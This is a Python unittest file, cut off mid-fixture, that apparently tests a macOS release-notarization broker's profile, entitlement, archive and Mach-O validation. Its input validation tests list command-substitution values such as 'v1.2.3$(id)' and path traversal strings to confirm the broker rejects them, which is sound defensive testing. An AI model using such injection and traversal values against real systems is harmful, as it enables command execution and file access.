from __future__ import annotations

import base64
import datetime
import hashlib
import importlib.util
import inspect
import json
import plistlib
import re
import stat
import struct
import subprocess
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest import mock


ROOT = Path(__file__).resolve().parent.parent
SPEC = importlib.util.spec_from_file_location("broker", ROOT / "scripts" / "broker.py")
assert SPEC and SPEC.loader
broker = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(broker)


def macho_with_info_plist(payload: bytes, *, order: str = "<", is_64: bool = True) -> bytes:
    """Build a minimal Mach-O image carrying a __TEXT,__info_plist section."""
    magics = {
        ("<", True): b"\xcf\xfa\xed\xfe",
        (">", True): b"\xfe\xed\xfa\xcf",
        ("<", False): b"\xce\xfa\xed\xfe",
        (">", False): b"\xfe\xed\xfa\xce",
    }
    segname = b"__TEXT".ljust(16, b"\0")
    sectname = b"__info_plist".ljust(16, b"\0")
    header_size = 32 if is_64 else 28
    section_size = 80 if is_64 else 68
    segment_size = (72 if is_64 else 56) + section_size
    offset = header_size + segment_size

    if is_64:
        segment = struct.pack(
            f"{order}II16sQQQQiiII", 0x19, segment_size, segname, 0, 0, 0, 0, 0, 0, 1, 0
        )
        section = struct.pack(
            f"{order}16s16sQQIIIIIIII",
            sectname, segname, 0, len(payload), offset, 0, 0, 0, 0, 0, 0, 0,
        )
        header = magics[(order, is_64)] + struct.pack(
            f"{order}IIIIIII", 0x0100000C, 0, 2, 1, segment_size, 0, 0
        )
    else:
        segment = struct.pack(
            f"{order}II16sIIIIiiII", 0x01, segment_size, segname, 0, 0, 0, 0, 0, 0, 1, 0
        )
        section = struct.pack(
            f"{order}16s16sIIIIIIIII",
            sectname, segname, 0, len(payload), offset, 0, 0, 0, 0, 0, 0,
        )
        header = magics[(order, is_64)] + struct.pack(
            f"{order}IIIIII", 0x0C, 0, 2, 1, segment_size, 0
        )
    return header + segment + section + payload


def fat_wrapper(image: bytes, *, count: int = 1) -> bytes:
    header = struct.pack(">II", 0xCAFEBABE, count)
    offset = 8 + 20 * count
    entries = b"".join(
        struct.pack(">IIIII", 0x0100000C, 0, offset, len(image), 0) for _ in range(count)
    )
    return header + entries + image


class ProfileTests(unittest.TestCase):
    def test_all_existing_profiles_are_declared(self) -> None:
        profiles = broker.load_profiles()
        self.assertEqual(
            set(profiles),
            {
                "better-kampfinsel",
                "printfilemanager",
                "threemfquicklook",
                "md2loop",
                "openconnct",
                "opendefendrwatchr",
                "openlabelr",
                "openlens",
                "openswitchr",
                "openwritr",
                "openzombr",
                "openzonr",
                "ptionsplus",
                "spacemender",
                "subvocal",
                "subvocal-light",
                "openpromptr",
            },
        )

    def test_profile_repository_identities_are_fixed(self) -> None:
        profiles = broker.load_profiles()
        self.assertEqual(profiles["md2loop"]["repository_id"], 1168645937)
        self.assertEqual(profiles["opendefendrwatchr"]["repository_id"], 1342759464)
        self.assertEqual(profiles["openzombr"]["repository_id"], 1350175894)
        self.assertEqual(profiles["openzonr"]["repository_id"], 1348990573)
        self.assertEqual(profiles["openconnct"]["repository_id"], 1342923126)
        self.assertEqual(profiles["openlabelr"]["repository_id"], 1490496835)
        self.assertEqual(profiles["openswitchr"]["repository_id"], 1342585430)
        self.assertEqual(profiles["openwritr"]["repository_id"], 1165782217)
        self.assertEqual(profiles["ptionsplus"]["repository_id"], 1165009675)
        self.assertEqual(profiles["openlens"]["repository_id"], 1341576271)
        self.assertEqual(profiles["spacemender"]["repository_id"], 1339151393)
        self.assertEqual(profiles["openpromptr"]["repository_id"], 1339874326)
        self.assertEqual(profiles["better-kampfinsel"]["repository_id"], 1345283003)

    def test_artifact_names_preserve_existing_release_contracts(self) -> None:
        profiles = broker.load_profiles()
        names = {
            name: [artifact["name"] for artifact in profile["artifacts"]]
            for name, profile in profiles.items()
        }
        self.assertEqual(names["md2loop"], ["md2loop-{version}-macos.dmg"])
        self.assertEqual(
            names["opendefendrwatchr"],
            [
                "OpenDefendrWatchr-v{version}-macOS-arm64.zip",
                "OpenDefendrWatchr-v{version}-macOS-arm64.dmg",
                "OpenDefendrWatchr-{version}.dmg",
            ],
        )
        self.assertEqual(
            names["openzombr"],
            [
                "OpenZombr-v{version}-macOS-arm64.zip",
                "OpenZombr-v{version}-macOS-arm64.dmg",
                "OpenZombr-{version}.dmg",
            ],
        )
        self.assertEqual(
            names["openzonr"],
            [
                "OpenZonr-v{version}-macOS-arm64.zip",
                "OpenZonr-v{version}-macOS-arm64.dmg",
                "OpenZonr-{version}.dmg",
            ],
        )
        self.assertEqual(
            names["openwritr"],
            [
                "OpenWritr-v{version}-macOS-arm64.zip",
                "OpenWritr-v{version}-macOS-arm64.dmg",
                "OpenWritr-{version}.dmg",
            ],
        )
        self.assertEqual(
            names["openswitchr"],
            [
                "OpenSwitchr-v{version}-macOS-arm64.zip",
                "OpenSwitchr-v{version}-macOS-arm64.dmg",
                "OpenSwitchr-{version}.dmg",
            ],
        )
        self.assertEqual(names["ptionsplus"], ["Ptions+.zip", "Ptions+.dmg"])
        self.assertEqual(
            names["spacemender"],
            [
                "SpaceMender-v{version}-macOS-arm64.zip",
                "SpaceMender-v{version}-macOS-arm64.dmg",
            ],
        )
        self.assertEqual(
            names["openpromptr"],
            [
                "OpenPromptr-v{version}-macOS-arm64.zip",
                "OpenPromptr-v{version}-macOS-arm64.dmg",
                "OpenPromptr-{version}.dmg",
            ],
        )
        self.assertEqual(
            names["openconnct"],
            [
                "OpenConnct-v{version}-macOS-universal.zip",
                "OpenConnct-v{version}-macOS-universal.dmg",
                "OpenConnct-{version}.dmg",
            ],
        )
        self.assertEqual(
            names["better-kampfinsel"],
            [
                "better-kampfinsel-v{version}-macOS-arm64.zip",
                "better-kampfinsel-v{version}-macOS-arm64.dmg",
            ],
        )

    def test_openlens_publishes_the_name_appupdater_looks_for(self) -> None:
        # AppUpdater only accepts "<repository>-<semver>.dmg". Without this copy,
        # installed apps never see the release.
        artifacts = broker.get_profile("openlens")["artifacts"]
        self.assertIn(
            {
                "type": "dmg",
                "name": "OpenLens-{version}.dmg",
                "copy_of": "OpenLens-v{version}-macOS-arm64.dmg",
            },
            artifacts,
        )

    def test_openwritr_publishes_the_name_appupdater_looks_for(self) -> None:
        profile = broker.get_profile("openwritr")
        artifacts = profile["artifacts"]
        self.assertIn(
            {
                "type": "dmg",
                "name": "OpenWritr-{version}.dmg",
                "copy_of": "OpenWritr-v{version}-macOS-arm64.dmg",
                "attest": False,
            },
            artifacts,
        )
        self.assertEqual(profile["dependency_lock"], "locks/openwritr-Package.resolved")
        self.assertEqual(profile["app_icon"], "Resources/AppIcon.icns")
        self.assertEqual(
            profile["nested_resource_bundles"],
            [{"path": "Contents/Resources/AppUpdater_AppUpdater.bundle"}],
        )
        self.assertTrue(artifacts[0].get("attest", True))
        self.assertFalse(artifacts[1]["attest"])
        lock = json.loads(broker.safe_profile_path(profile["dependency_lock"]).read_text())
        self.assertEqual(
            {pin["identity"]: pin["state"]["revision"] for pin in lock["pins"]},
            {
                "appupdater": "4826e7205ed0159347de84b19960f4ba0e535504",
                "fluidaudio": "a4a2679591e9c9c2fa73c417f60c5cdc1930bdfb",
                "version": "3043fcd2a50375db76d89ff206a612471833d1c2",
            },
        )

    def test_artifact_copy_must_follow_an_original_of_the_same_type(self) -> None:
        dmg = {"type": "dmg", "name": "App-v{version}.dmg"}
        zip_ = {"type": "zip", "name": "App-v{version}.zip"}
        broker.validate_artifact_policy(
            "demo", [dmg, {"type": "dmg", "name": "App-{version}.dmg", "copy_of": dmg["name"]}]
        )
        rejected = {
            "copy before its original": [
                {"type": "dmg", "name": "App-{version}.dmg", "copy_of": dmg["name"]},
                dmg,
            ],
            "copy of a different type": [
                zip_,
                {"type": "dmg", "name": "App-{version}.dmg", "copy_of": zip_["name"]},
            ],
            "copy of nothing": [
                dmg,
                {"type": "dmg", "name": "App-{version}.dmg", "copy_of": "Other.dmg"},
            ],
            "duplicate name": [dmg, dict(dmg)],
            "case-only duplicate": [dmg, {"type": "dmg", "name": "app-v{version}.DMG"}],
            "name not matching type": [{"type": "dmg", "name": "App-{version}.zip"}],
            "unknown field": [dict(dmg, sign=False)],
            "non-boolean attestation policy": [dict(dmg, attest="no")],
            "no attested artifact": [dict(dmg, attest=False)],
            "copy with conflicting attestation policy": [
                dmg,
                {
                    "type": "dmg",
                    "name": "App-{version}.dmg",
                    "copy_of": dmg["name"],
                    "attest": False,
                },
            ],
            "path traversal": [{"type": "dmg", "name": "../App-{version}.dmg"}],
            "empty list": [],
        }
        for label, artifacts in rejected.items():
            with self.subTest(label):
                with self.assertRaises(broker.BrokerError):
                    broker.validate_artifact_policy("demo", artifacts)

    def test_attestation_manifest_contains_only_declared_subjects(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            path = Path(temporary) / "attestation-subjects.sha256"
            broker.write_attestation_subjects(
                path,
                [
                    {"name": "App.zip", "sha256": "a" * 64, "attest": True},
                    {"name": "App.dmg", "sha256": "b" * 64, "attest": False},
                    {"name": "Alias.dmg", "sha256": "b" * 64, "attest": False},
                ],
            )
            self.assertEqual(path.read_text(), f"{'a' * 64}  App.zip\n")

    def test_all_other_profile_artifacts_remain_attested_by_default(self) -> None:
        profiles = broker.load_profiles()
        excluded = {
            artifact["name"]
            for artifact in profiles["openwritr"]["artifacts"]
            if not artifact.get("attest", True)
        }
        self.assertEqual(
            excluded,
            {
                "OpenWritr-v{version}-macOS-arm64.dmg",
                "OpenWritr-{version}.dmg",
            },
        )
        for name, profile in profiles.items():
            if name == "openwritr":
                continue
            with self.subTest(profile=name):
                self.assertTrue(
                    all(artifact.get("attest", True) for artifact in profile["artifacts"])
                )

    def test_profiles_shipping_nested_code_are_declared(self) -> None:
        # spacemender ships a privileged XPC helper; openconnct ships a CoreAudio
        # HAL plug-in; openlens ships a camera system extension; better-kampfinsel
        # ships a Safari web extension appex; threemfquicklook ships two Quick Look
        # appex bundles, which are sandboxed, read-only and hold no network
        # entitlement; openlabelr ships two command-line helpers next to its main
        # executable, a PDF page renderer and an Apple Intelligence client, both
        # started only by the app, without entitlements, launchd jobs or bundles.
        # Any new profile that embeds nested code must be added here
        # deliberately so the extra signing and validation surface is reviewed.
        profiles = broker.load_profiles()
        shipping = {
            name for name, profile in profiles.items() if profile.get("nested_executables")
        }
        self.assertEqual(
            shipping,
            {
                "better-kampfinsel",
                "openconnct",
                "openlabelr",
                "openlens",
                "spacemender",
                "threemfquicklook",
            },
        )

    def test_better_kampfinsel_declares_exactly_one_safari_extension(self) -> None:
        """The carrier app embeds one appex and nothing else.

        A Safari web extension is only trustworthy if the payload Safari loads is
        the payload that was reviewed, so the appex is pinned by path, identifier
        and package type. XPC! is what an app extension declares; anything else
        under Contents/PlugIns would be a different kind of nested code and has to
        be argued for separately.
        """
        profile = broker.load_profiles()["better-kampfinsel"]
        specs = profile["nested_executables"]
        self.assertEqual(len(specs), 1)
        spec = specs[0]
        self.assertEqual(
            spec["plugin_bundle"]["path"],
            "Contents/PlugIns/better kampfinsel Extension.appex",
        )
        self.assertEqual(spec["plugin_bundle"]["package_type"], "XPC!")
        self.assertEqual(spec["identifier"], "com.trsdn.better-kampfinsel.Extension")
        self.assertEqual(spec["plugin_bundle"]["identifier"], spec["identifier"])
        # The extension must stay inside the carrier's identifier namespace;
        # Safari refuses to load an appex that claims an unrelated identity.
        self.assertTrue(spec["identifier"].startswith(profile["bundle_identifier"] + "."))

    def test_better_kampfinsel_extension_holds_no_network_entitlement(self) -> None:
        """The extension process never opens a connection of its own.

        Its content script runs in Safari's page context, not in the appex, and it
        only reads numbers the game already rendered. Granting the appex outgoing
        network access would widen the sandbox past anything the code does, so the
        absence is asserted rather than left to reviewer memory.
        """
        profile = broker.load_profiles()["better-kampfinsel"]
        spec = profile["nested_executables"][0]
        path = broker.safe_profile_path(spec["entitlements"])
        entitlements = plistlib.loads(path.read_bytes())
        self.assertTrue(entitlements["com.apple.security.app-sandbox"])
        self.assertNotIn("com.apple.security.network.client", entitlements)
        self.assertNotIn("com.apple.security.network.server", entitlements)

    def test_no_profile_ships_the_debug_entitlement(self) -> None:
        """get-task-allow lets a debugger attach, and notarization rejects it.

        A local Xcode build sets it by default, so it is exactly the flag that
        travels unnoticed from a developer machine into a profile's entitlements.
        """
        profiles = broker.load_profiles()
        for name, profile in profiles.items():
            paths = [profile["entitlements"]]
            paths += [
                spec["entitlements"]
                for spec in profile.get("nested_executables", [])
                if "entitlements" in spec
            ]
            for relative in paths:
                entitlements = plistlib.loads(broker.safe_profile_path(relative).read_bytes())
                self.assertNotIn(
                    "com.apple.security.get-task-allow",
                    entitlements,
                    f"{name} ships the debug entitlement in {relative}",
                )

    def test_spacemender_declares_exactly_one_privileged_helper(self) -> None:
        profile = broker.load_profiles()["spacemender"]
        specs = profile["nested_executables"]
        self.assertEqual(len(specs), 1)
        spec = specs[0]
        self.assertEqual(spec["path"], "Contents/MacOS/SpaceMenderDefenderHelper")
        self.assertEqual(spec["identifier"], "app.spacemender.SpaceMender.DefenderHelper")
        self.assertEqual(
            spec["launch_daemon"]["path"],
            "Contents/Library/LaunchDaemons/app.spacemender.SpaceMender.DefenderHelper.plist",
        )
        self.assertEqual(spec["launch_daemon"]["label"], spec["identifier"])

    def test_spacemender_helper_client_requirement_is_pinned_to_the_profile(self) -> None:
        """The helper only accepts a client signed by this team.

        The expectation is written with placeholders so that changing the team
        ID or bundle identifier in the profile cannot leave a stale requirement
        silently accepted: a helper compiled against the old values stops
        matching and the preflight rejects it.
        """
        profile = broker.load_profiles()["spacemender"]
        spec = profile["nested_executables"][0]
        rendered = broker.render_expected_value(
            spec["embedded_info_plist"]["SpaceMenderAuthorizedClientRequirement"],
            profile,
            spec,
        )
        self.assertEqual(
            rendered,
            'anchor apple generic and identifier "app.spacemender.SpaceMender" '
            'and certificate leaf[subject.OU] = "G69Z5BNY97"',
        )


class RequestSurfaceTests(unittest.TestCase):
    """The dispatch surfaces must list exactly the profiles that exist.

    A profile that is registered but missing from request.sh or the workflow
    dropdown looks onboarded and is documented as usable, yet every attempt to
    release it is rejected before it reaches the broker.
    """

    def _profile_names(self) -> set[str]:
        return set(broker.load_profiles())

    def test_request_script_accepts_every_profile(self) -> None:
        script = (ROOT / "scripts" / "request.sh").read_text(encoding="utf-8")
        match = re.search(r"^\s*([a-z0-9|-]+)\)\s*;;", script, re.MULTILINE)
        self.assertIsNotNone(match, "request.sh no longer has a recognisable app allowlist")
        self.assertEqual(set(match.group(1).split("|")), self._profile_names())

    def test_request_usage_message_lists_every_profile(self) -> None:
        script = (ROOT / "scripts" / "request.sh").read_text(encoding="utf-8")
        match = re.search(r"Usage: \$0 \{([a-z0-9|-]+)\}", script)
        self.assertIsNotNone(match, "request.sh no longer has a recognisable usage message")
        self.assertEqual(set(match.group(1).split("|")), self._profile_names())

    def test_workflow_dropdown_offers_every_profile(self) -> None:
        workflow = (ROOT / ".github" / "workflows" / "notarize.yml").read_text(encoding="utf-8")
        block = re.search(r"options:\n((?:\s*-\s*[a-z0-9-]+\n)+)", workflow)
        self.assertIsNotNone(block, "notarize.yml no longer has a recognisable profile dropdown")
        offered = {line.strip().lstrip("- ").strip() for line in block.group(1).splitlines() if line.strip()}
        self.assertEqual(offered, self._profile_names())


class InputValidationTests(unittest.TestCase):
    def test_tag_validation(self) -> None:
        self.assertEqual(broker.validate_tag("v1.2.3"), "1.2.3")
        self.assertEqual(broker.validate_tag("v1.2.3-rc.1"), "1.2.3-rc.1")
        for invalid in (
            "main",
            "1.2.3",
            "v1",
            "v1.2.3/../../main",
            "v1.2.3$(id)",
            "v1.2.3\nmain",
        ):
            with self.subTest(invalid=invalid):
                with self.assertRaises(broker.BrokerError):
                    broker.validate_tag(invalid)

    def test_request_id_validation(self) -> None:
        self.assertEqual(broker.normalize_request_id("req-123"), "req-123")
        for invalid in ("../request", "with space", "req-$(id)", "x" * 81):
            with self.subTest(invalid=invalid):
                with self.assertRaises(broker.BrokerError):
                    broker.normalize_request_id(invalid)

    def test_zip_path_validation_rejects_traversal(self) -> None:
        for invalid in ("../evil", "/absolute", "Root.app\\..\\evil", "a/\x00b"):
            with self.subTest(invalid=invalid):
                with self.assertRaises(broker.BrokerError):
                    broker.normalized_zip_path(invalid)


class ArchiveValidationTests(unittest.TestCase):
    def setUp(self) -> None:
        self.profile = broker.get_profile("openpromptr")

    def test_archive_rejects_content_outside_expected_bundle(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            archive = Path(temporary) / "bad.zip"
            with zipfile.ZipFile(archive, "w") as handle:
                handle.writestr("unexpected.txt", "bad")
            with self.assertRaises(broker.BrokerError):
                broker.inspect_zip(archive, self.profile)

    def test_archive_rejects_symlink_entries(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            archive = Path(temporary) / "symlink.zip"
            entry = zipfile.ZipInfo("OpenPromptr.app/Contents/MacOS/link")
            entry.create_system = 3
            entry.external_attr = (stat.S_IFLNK | 0o777) << 16
            with zipfile.ZipFile(archive, "w") as handle:
                handle.writestr(entry, "../../outside")
            with self.assertRaises(broker.BrokerError):
                broker.inspect_zip(archive, self.profile)

    def test_archive_rejects_appledouble_metadata(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            archive = Path(temporary) / "appledouble.zip"
            with zipfile.ZipFile(archive, "w") as handle:
                handle.writestr("OpenPromptr.app/Contents/._Info.plist", "bad")
            with self.assertRaises(broker.BrokerError):
                broker.inspect_zip(archive, self.profile)


class SignedEntitlementsTests(unittest.TestCase):
    ENTITLEMENTS_XML = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
        b'"https://www.apple.com/DTDs/PropertyList-1.0.dtd">'
        b'<plist version="1.0"><dict/></plist>\n'
    )

    def test_codesign_diagnostics_are_not_appended_to_stdout_plist(self) -> None:
        completed = subprocess.CompletedProcess(
            args=[],
            returncode=0,
            stdout=self.ENTITLEMENTS_XML,
            stderr=(
                b"Executable=/tmp/OpenPromptr.app/Contents/MacOS/"
                b"OpenPromptr\n"
            ),
        )
        with mock.patch.object(
            broker.subprocess, "run", return_value=completed
        ) as codesign:
            entitlements = broker.read_signed_entitlements(
                Path("/tmp/OpenPromptr.app")
            )

        self.assertEqual(entitlements, {})
        codesign.assert_called_once_with(
            [
                "codesign",
                "-d",
                "--xml",
                "--entitlements",
                "-",
                "/tmp/OpenPromptr.app",
            ],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            check=False,
        )

    def test_xml_plist_is_bounded_when_codesign_uses_stderr(self) -> None:
        completed = subprocess.CompletedProcess(
            args=[],
            returncode=0,
            stdout=b"",
            stderr=(
                b"Executable=/tmp/Test.app/Contents/MacOS/Test\n"
                + self.ENTITLEMENTS_XML
                + b"codesign diagnostic after plist\n"
            ),
        )
        with mock.patch.object(broker.subprocess, "run", return_value=completed):
            entitlements = broker.read_signed_entitlements(Path("/tmp/Test.app"))

        self.assertEqual(entitlements, {})


class NestedExecutablePolicyTests(unittest.TestCase):
    def base_profile(self, **overrides: object) -> dict:
        profile: dict = {
            "executable": "Demo",
            "bundle_identifier": "com.example.Demo",
            "team_id": "ABCDE12345",
            "nested_executables": [
                {
                    "path": "Contents/MacOS/DemoHelper",
                    "identifier": "com.example.Demo.Helper",
                    "entitlements": "entitlements/openpromptr.plist",
                }
            ],
        }
        profile.update(overrides)
        return profile

    def assert_rejected(self, profile: dict) -> None:
        with self.assertRaises(broker.BrokerError):
            broker.validate_nested_executable_policy("demo", profile)

    def test_minimal_policy_is_accepted(self) -> None:
        broker.validate_nested_executable_policy("demo", self.base_profile())

    def test_profile_without_nested_executables_is_unaffected(self) -> None:
        broker.validate_nested_executable_policy("demo", {"executable": "Demo"})

    def test_team_id_is_required_for_nested_code(self) -> None:
        profile = self.base_profile()
        del profile["team_id"]
        self.assert_rejected(profile)

    def test_unsafe_nested_paths_are_rejected(self) -> None:
        for path in (
            "Contents/../../evil",
            "/Contents/MacOS/Helper",
            "Contents/MacOS/*",
            "Contents/MacOS/../Helper",
            "MacOS/Helper",
            "Contents",
            "",
        ):
            with self.subTest(path=path):
                profile = self.base_profile()
                profile["nested_executables"][0]["path"] = path
                self.assert_rejected(profile)

    def test_main_executable_cannot_be_redeclared_as_nested(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"][0]["path"] = "Contents/MacOS/Demo"
        self.assert_rejected(profile)

    def test_duplicate_nested_paths_are_rejected(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"].append(dict(profile["nested_executables"][0]))
        self.assert_rejected(profile)

    def test_unknown_nested_fields_are_rejected(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"][0]["codesign_flags"] = "--deep"
        self.assert_rejected(profile)

    def test_nested_entitlements_cannot_escape_the_profile_directory(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"][0]["entitlements"] = "../scripts/broker.py"
        self.assert_rejected(profile)

    def test_empty_nested_list_must_be_omitted(self) -> None:
        self.assert_rejected(self.base_profile(nested_executables=[]))

    def test_embedded_info_plist_placeholders_are_restricted(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"][0]["embedded_info_plist"] = {"Key": "{apple_password}"}
        self.assert_rejected(profile)

    def test_embedded_info_plist_supports_declared_placeholders(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"][0]["embedded_info_plist"] = {
            "Requirement": 'identifier "{bundle_identifier}" and OU = "{team_id}"'
        }
        broker.validate_nested_executable_policy("demo", profile)

    def test_launch_daemon_policy_is_accepted(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"][0]["launch_daemon"] = {
            "path": "Contents/Library/LaunchDaemons/com.example.Demo.Helper.plist",
            "label": "com.example.Demo.Helper",
        }
        broker.validate_nested_executable_policy("demo", profile)

    def test_launch_daemon_must_live_in_the_launch_daemons_directory(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"][0]["launch_daemon"] = {
            "path": "Contents/Resources/daemon.plist",
            "label": "com.example.Demo.Helper",
        }
        self.assert_rejected(profile)

    def test_launch_daemon_requires_exactly_path_and_label(self) -> None:
        profile = self.base_profile()
        profile["nested_executables"][0]["launch_daemon"] = {
            "path": "Contents/Library/LaunchDaemons/com.example.Demo.Helper.plist"
        }
        self.assert_rejected(profile)

    def test_invalid_team_id_is_rejected_by_the_schema(self) -> None:
        for team_id in ("abcde12345", "ABCDE1234", "ABCDE123456", "ABCDE 1234"):
            with self.subTest(team_id=team_id):
                self.assertIsNone(broker.TEAM_ID_PATTERN.fullmatch(team_id))
        self.assertIsNotNone(broker.TEAM_ID_PATTERN.fullmatch("ABCDE12345"))

    def plugin_profile(self, **overrides: object) -> dict:
        # A CoreAudio HAL plug-in: a bundle whose own Mach-O is the declared nested
        # executable, with no launch daemon because coreaudiod loads it directly.
        profile: dict = {
            "executable": "Demo",
            "bundle_identifier": "com.example.Demo",
            "team_id": "ABCDE12345",
            "nested_executables": [
                {
                    "path": "Contents/Library/Audio/Plug-Ins/HAL/Demo.driver/Contents/MacOS/Demo",
                    "identifier": "com.example.Demo.driver",
                    "entitlements": "entitlements/openpromptr.plist",
                    "plugin_bundle": {
                        "path": "Contents/Library/Audio/Plug-Ins/HAL/Demo.driver",
                        "identifier": "com.example.Demo.driver",
                        "package_type": "BNDL",
                    },
                }
            ],
        }
        profile.update(overrides)
        return profile

    def test_plugin_bundle_policy_is_accepted(self) -> None:
        broker.validate_nested_executable_policy("demo", self.plugin_profile())

    def test_plugin_bundle_cannot_be_combined_with_a_launch_daemon(self) -> None:
        profile = self.plugin_profile()
        profile["nested_executables"][0]["launch_daemon"] = {
            "path": "Contents/Library/LaunchDaemons/com.example.Demo.driver.plist",
            "label": "com.example.Demo.driver",
        }
        self.assert_rejected(profile)

    def test_plugin_bundle_requires_exactly_path_identifier_and_package_type(self) -> None:
        for plugin in (
            {"path": "Contents/Library/Audio/Plug-Ins/HAL/Demo.driver", "identifier": "com.example.Demo.driver"},
            {
                "path": "Contents/Library/Audio/Plug-Ins/HAL/Demo.driver",
                "identifier": "com.example.Demo.driver",
                "package_type": "BNDL",
                "label": "extra",
            },
        ):
            with self.subTest(plugin=plugin):
                profile = self.plugin_profile()
                profile["nested_executables"][0]["plugin_bundle"] = plugin
                self.assert_rejected(profile)

    def test_plugin_bundle_must_end_in_a_plugin_suffix(self) -> None:
        profile = self.plugin_profile()
        profile["nested_executables"][0]["plugin_bundle"]["path"] = (
            "Contents/Library/Audio/Plug-Ins/HAL/Demo.bundle"
        )
        profile["nested_executables"][0]["path"] = (
            "Contents/Library/Audio/Plug-Ins/HAL/Demo.bundle/Contents/MacOS/Demo"
        )
        self.assert_rejected(profile)

    def test_plugin_bundle_executable_must_live_inside_the_bundle(self) -> None:
        profile = self.plugin_profile()
        profile["nested_executables"][0]["path"] = "Contents/MacOS/Demo"
        self.assert_rejected(profile)

    def test_plugin_bundle_package_type_is_restricted(self) -> None:
        profile = self.plugin_profile()
        profile["nested_executables"][0]["plugin_bundle"]["package_type"] = "APPL"
        self.assert_rejected(profile)

    def test_plugin_bundle_path_must_be_safe(self) -> None:
        profile = self.plugin_profile()
        profile["nested_executables"][0]["plugin_bundle"]["path"] = "../evil.driver"
        self.assert_rejected(profile)

    def system_extension_profile(self, **overrides: object) -> dict:
        # A camera System Extension: same shape as a HAL plug-in, but launchd-free
        # and carrying the SYSX package type instead of BNDL.
        profile: dict = {
            "executable": "Demo",
            "bundle_identifier": "com.example.Demo",
            "team_id": "ABCDE12345",
            "nested_executables": [
                {
                    "path": (
                        "Contents/Library/SystemExtensions/com.example.Demo.camera"
                        ".systemextension/Contents/MacOS/com.example.Demo.camera"
                    ),
                    "identifier": "com.example.Demo.camera",
                    "entitlements": "entitlements/openpromptr.plist",
                    "plugin_bundle": {
                        "path": (
                            "Contents/Library/SystemExtensions/com.example.Demo.camera"
                            ".systemextension"
                        ),
                        "identifier": "com.example.Demo.camera",
                        "package_type": "SYSX",
                    },
                }
            ],
        }
        profile.update(overrides)
        return profile

    def test_system_extension_policy_is_accepted(self) -> None:
        broker.validate_nested_executable_policy("demo", self.system_extension_profile())

    def test_system_extension_must_declare_the_sysx_package_type(self) -> None:
        profile = self.system_extension_profile()
        profile["nested_executables"][0]["plugin_bundle"]["package_type"] = "BNDL"
        self.assert_rejected(profile)

    def test_plugin_suffix_and_package_type_must_agree(self) -> None:
        # The two kinds are pinned to each other, so a bundle cannot borrow the
        # suffix of one and the package type of the other.
        profile = self.plugin_profile()
        profile["nested_executables"][0]["plugin_bundle"]["package_type"] = "SYSX"
        self.assert_rejected(profile)

    def test_an_application_is_never_an_embeddable_bundle(self) -> None:
        for profile in (self.plugin_profile(), self.system_extension_profile()):
            with self.subTest(profile=profile["nested_executables"][0]["identifier"]):
                profile["nested_executables"][0]["plugin_bundle"]["package_type"] = "APPL"
                self.assert_rejected(profile)

    def test_every_pinnable_suffix_is_also_a_policed_nested_bundle(self) -> None:
        # A suffix that may be pinned but is not policed as a nested bundle would
        # be allowed through undeclared, which is the opposite of the intent.
        for suffix in broker.PLUGIN_BUNDLE_SUFFIXES:
            with self.subTest(suffix=suffix):
                self.assertIn(suffix, broker.NESTED_BUNDLE_SUFFIXES)


class EmbeddedInfoPlistTests(unittest.TestCase):
    PAYLOAD = plistlib.dumps(
        {
            "CFBundleIdentifier": "com.example.Demo.Helper",
            "ClientRequirement": 'certificate leaf[subject.OU] = "ABCDE12345"',
        }
    )

    def write(self, data: bytes) -> Path:
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        path = Path(directory.name) / "helper"
        path.write_bytes(data)
        return path

    def test_reads_thin_images_in_every_supported_layout(self) -> None:
        for order in ("<", ">"):
            for is_64 in (True, False):
                with self.subTest(order=order, is_64=is_64):
                    image = macho_with_info_plist(self.PAYLOAD, order=order, is_64=is_64)
                    value = broker.read_embedded_info_plist(self.write(image))
                    self.assertEqual(value["CFBundleIdentifier"], "com.example.Demo.Helper")

    def test_reads_a_single_slice_fat_image(self) -> None:
        image = fat_wrapper(macho_with_info_plist(self.PAYLOAD))
        value = broker.read_embedded_info_plist(self.write(image))
        self.assertEqual(value["CFBundleIdentifier"], "com.example.Demo.Helper")

    def test_rejects_multi_slice_fat_images(self) -> None:
        image = fat_wrapper(macho_with_info_plist(self.PAYLOAD), count=2)
        with self.assertRaises(broker.BrokerError):
            broker.read_embedded_info_plist(self.write(image))

    def test_rejects_images_without_the_section(self) -> None:
        image = macho_with_info_plist(self.PAYLOAD).replace(
            b"__info_plist".ljust(16, b"\0"), b"__text".ljust(16, b"\0")
        )
        with self.assertRaises(broker.BrokerError):
            broker.read_embedded_info_plist(self.write(image))

    def test_rejects_a_section_pointing_outside_the_image(self) -> None:
        image = macho_with_info_plist(self.PAYLOAD)
        with self.assertRaises(broker.BrokerError):
            broker.read_embedded_info_plist(self.write(image[:-4]))

    def test_rejects_non_macho_files(self) -> None:
        with self.assertRaises(broker.BrokerError):
            broker.read_embedded_info_plist(self.write(b"not a mach-o image"))


class BundleFixtureMixin:
    ARM64_MACHO = macho_with_info_plist(
        plistlib.dumps(
            {
                "CFBundleIdentifier": "com.example.Demo.Helper",
                "ClientRequirement": 'anchor apple generic and certificate leaf[subject.OU] = "ABCDE12345"',
            }
        )
    )

    def build_profile(self) -> dict:
        return {
            "bundle_name": "Demo.app",
            "bundle_identifier": "com.example.Demo",
            "bundle_display_name": "Demo",
            "executable": "Demo",
            "package_type": "APPL",
            "architectures": ["arm64"],
            "minimum_system_version": "14.0",
            "team_id": "ABCDE12345",
            "max_files": 500,
            "max_uncompressed_bytes": 10_000_000,
            "nested_executables": [
                {
                    "path": "Contents/MacOS/DemoHelper",
                    "identifier": "com.example.Demo.Helper",
